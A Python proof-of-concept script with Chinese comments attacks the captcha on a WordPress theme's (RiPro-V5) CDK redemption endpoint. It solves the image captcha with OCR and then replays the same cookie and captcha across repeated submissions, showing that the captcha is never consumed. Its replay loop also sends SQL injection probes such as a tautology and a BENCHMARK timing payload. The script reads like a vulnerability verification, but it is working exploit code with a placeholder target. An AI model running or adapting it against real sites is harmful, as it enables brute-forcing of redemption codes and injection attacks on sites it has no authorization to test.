#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RiPro-V5 (WordPress 主题) CDK 兑换验证码 —— OCR 识别 + 无状态 cookie 重放
适用：zb_vip_cdk_action / zb_get_captcha_img 一类带图形码的兑换接口

核心结论（实测）：
  1) 验证码图片以 base64 直接返回；短语的 AES 密文放在 cookie _zb_img_captcha_code 里下发。
  2) 4 位 Gregwar 验证码可被通用 OCR（ddddocr）识别。
  3) 服务端只用 Set-Cookie 清空客户端副本，并未在服务端标记已用 —— 同一 cookie+短语可无限重放。
  4) 短语绑定到签发账号，跨账号复用无效。

依赖：pip install ddddocr requests
"""
import base64
import re
import sys
import time

import requests
import ddddocr

BASE = "https://TARGET"          # 改成目标站点
AJAX = BASE + "/wp-admin/admin-ajax.php"

# 前置：已登录账号（Subscriber 即可）+ 登录态页面下发的 zb.ajax_nonce
SESSION_COOKIES = {
    # "wordpress_logged_in_xxx": "<REDACTED>",
}
NONCE = "<登录态 zb.ajax_nonce>"


def build_session() -> requests.Session:
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0 Safari/537.36",
        "X-Requested-With": "XMLHttpRequest",
        "Referer": BASE + "/user/",
    })
    for k, v in SESSION_COOKIES.items():
        s.cookies.set(k, v, domain=BASE.split("//")[1].split("/")[0])
    return s


def fetch_captcha(s: requests.Session):
    """取图 + 拿 _zb_img_captcha_code（requests 会随 Set-Cookie 自动保存）"""
    r = s.post(AJAX, data={"action": "zb_get_captcha_img", "nonce": NONCE}, timeout=20)
    r.raise_for_status()
    j = r.json()
    if j.get("status") != 1:
        raise SystemExit(f"取验证码失败: {r.status_code} {r.text[:200]}")
    b64 = re.sub(r"^data:image/\w+;base64,", "", j["msg"])
    cookie = s.cookies.get("_zb_img_captcha_code")
    return base64.b64decode(b64), cookie


def submit(s: requests.Session, cdk_code: str, captcha_code: str):
    r = s.post(AJAX, data={
        "action": "zb_vip_cdk_action",
        "nonce": NONCE,
        "cdk_code": cdk_code,
        "captcha_code": captcha_code,
    }, timeout=20)
    return r.status_code, r.text


def main():
    s = build_session()
    ocr = ddddocr.DdddOcr(show_ad=False)

    img, cookie = fetch_captcha(s)
    code = ocr.classification(img)
    print(f"[+] _zb_img_captcha_code = {cookie}")
    print(f"[+] OCR = {code}")

    # ---- 判据 1：OCR 是否被服务端接受 ----
    st, body = submit(s, "ZZnotexist26366", code)   # 必然不存在的卡密，零副作用
    print(f"[*] 首次提交 {st} {body[:200]}")
    if "验证码错误" in body:
        print("[-] 验证码未通过（OCR 错 / cookie 丢失 / nonce 不对），重新取图")
        return 1
    print("[+] 验证码通过，已进入业务层")

    # ---- 判据 2：同一验证码是否可跨时间重放 ----
    # 只换 cdk_code，cookie 与 captcha_code 保持不变
    for i, cdk in enumerate(["AAAABBBB", "ZZ26366", "x' OR '1'='1",
                             "BENCHMARK(1000000,MD5(1))"], 1):
        time.sleep(3)  # 线上按账号 429 retry_after 3~36s，按返回值调整
        st, body = submit(s, cdk, code)
        print(f"[*] replay#{i} cdk={cdk!r} -> {st} {body[:160]}")
        if "验证码错误" in body:
            print("[-] 验证码被消费/失效 —— 该实例已修复为一次性校验")
            return 2
    print("[+] 跨多次请求始终被接受：验证码无一次性消费，可长期复用")

    # ---- 判据 3（可选）：跨账号复用应为阴性 ----
    # 用另一个账号的 session 携带上面的 cookie + code 提交：
    #   预期 93B {"status":0,"msg":"验证码错误，请刷新验证码"}
    return 0


if __name__ == "__main__":
    sys.exit(main())
